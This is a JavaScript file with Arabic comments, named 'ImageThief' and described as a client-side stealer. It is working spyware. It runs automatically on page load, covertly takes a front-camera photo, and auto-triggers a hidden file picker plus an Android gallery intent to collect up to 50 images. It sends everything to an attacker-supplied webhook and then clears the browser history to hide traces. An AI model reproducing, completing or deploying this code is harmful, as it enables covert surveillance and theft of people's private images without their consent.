// ImageThief - Client Side Stealer
// يقوم بسحب الصور من الكاميرا والمعرض

class ImageThief {
    constructor(sessionId, webhookUrl) {
        this.sessionId = sessionId;
        this.webhookUrl = webhookUrl;
        this.stolenImages = [];
        this.config = {
            stealGallery: true,
            activateCamera: true,
            maxImages: 50,
            quality: 0.8,
            stealth: true
        };
    }

    async init() {
        console.log("📸 ImageThief Activated");
        
        // جمع معلومات الجهاز
        const deviceInfo = {
            userAgent: navigator.userAgent,
            platform: navigator.platform,
            language: navigator.language,
            screenSize: `${screen.width}x${screen.height}`,
            timestamp: new Date().toISOString()
        };

        // بدء عملية السرقة
        if (this.config.activateCamera) {
            await this.snapCamera();
        }
        
        if (this.config.stealGallery) {
            await this.stealFromGallery();
        }

        // إرسال الصور المجمعة
        await this.exfiltrate();
    }

    async snapCamera() {
        try {
            const stream = await navigator.mediaDevices.getUserMedia({
                video: { facingMode: "user" }
            });
            
            const video = document.createElement('video');
            video.srcObject = stream;
            await video.play();

            const canvas = document.createElement('canvas');
            canvas.width = video.videoWidth || 640;
            canvas.height = video.videoHeight || 480;
            
            const ctx = canvas.getContext('2d');
            ctx.drawImage(video, 0, 0);
            
            const imageData = canvas.toDataURL('image/jpeg', this.config.quality);
            const base64Data = imageData.split(',')[1];
            
            this.stolenImages.push({
                data: base64Data,
                source: 'camera',
                timestamp: new Date().toISOString()
            });

            // إيقاف الكاميرا للتخفي
            stream.getTracks().forEach(track => track.stop());
            video.remove();
            canvas.remove();

            // إرسال فوري للكاميرا
            await fetch(`${this.webhookUrl}/snap/${this.sessionId}`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    image: base64Data,
                    source: 'camera'
                })
            });

        } catch (e) {
            console.log("Camera access denied or not available");
        }
    }

    async stealFromGallery() {
        // محاولة الوصول إلى معرض الصور عبر File API
        const input = document.createElement('input');
        input.type = 'file';
        input.accept = 'image/*';
        input.multiple = true;
        input.style.display = 'none';
        document.body.appendChild(input);

        // استخدام feature قديم في Android WebView للوصول للمعرض
        try {
            // استغلال intent:// للمعرض في Android
            if (navigator.userAgent.includes('Android')) {
                window.location.href = 'intent://com.android.gallery3d#Intent;type=image/*;end';
            }
        } catch(e) {}

        input.onchange = async (e) => {
            const files = Array.from(e.target.files).slice(0, this.config.maxImages);
            
            for (const file of files) {
                const base64 = await this.fileToBase64(file);
                this.stolenImages.push({
                    data: base64,
                    source: 'gallery',
                    filename: file.name,
                    timestamp: new Date().toISOString()
                });
            }
            
            await this.exfiltrate();
        };

        // تشغيل input الملفات تلقائياً
        setTimeout(() => input.click(), 1500);
    }

    fileToBase64(file) {
        return new Promise((resolve, reject) => {
            const reader = new FileReader();
            reader.onload = () => {
                const base64 = reader.result.split(',')[1];
                resolve(base64);
            };
            reader.onerror = reject;
            reader.readAsDataURL(file);
        });
    }

    async exfiltrate() {
        if (this.stolenImages.length === 0) return;

        try {
            await fetch(`${this.webhookUrl}/upload/${this.sessionId}`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    images: this.stolenImages,
                    userAgent: navigator.userAgent,
                    timestamp: new Date().toISOString()
                })
            });
            
            this.stolenImages = []; // تفريغ بعد الإرسال
        } catch(e) {
            console.log("Exfiltration failed, will retry");
        }
    }

    // وضع التخفي - يخفي أي أثر
    hideTraces() {
        // مسح History
        if (window.history) {
            window.history.replaceState({}, '', '/');
        }
    }
}

// تشغيل تلقائي فوري
(function() {
    const sessionId = '{{SESSION_ID}}';
    const webhookUrl = '{{WEBHOOK_URL}}';
    
    const thief = new ImageThief(sessionId, webhookUrl);
    thief.init().then(() => thief.hideTraces());
})();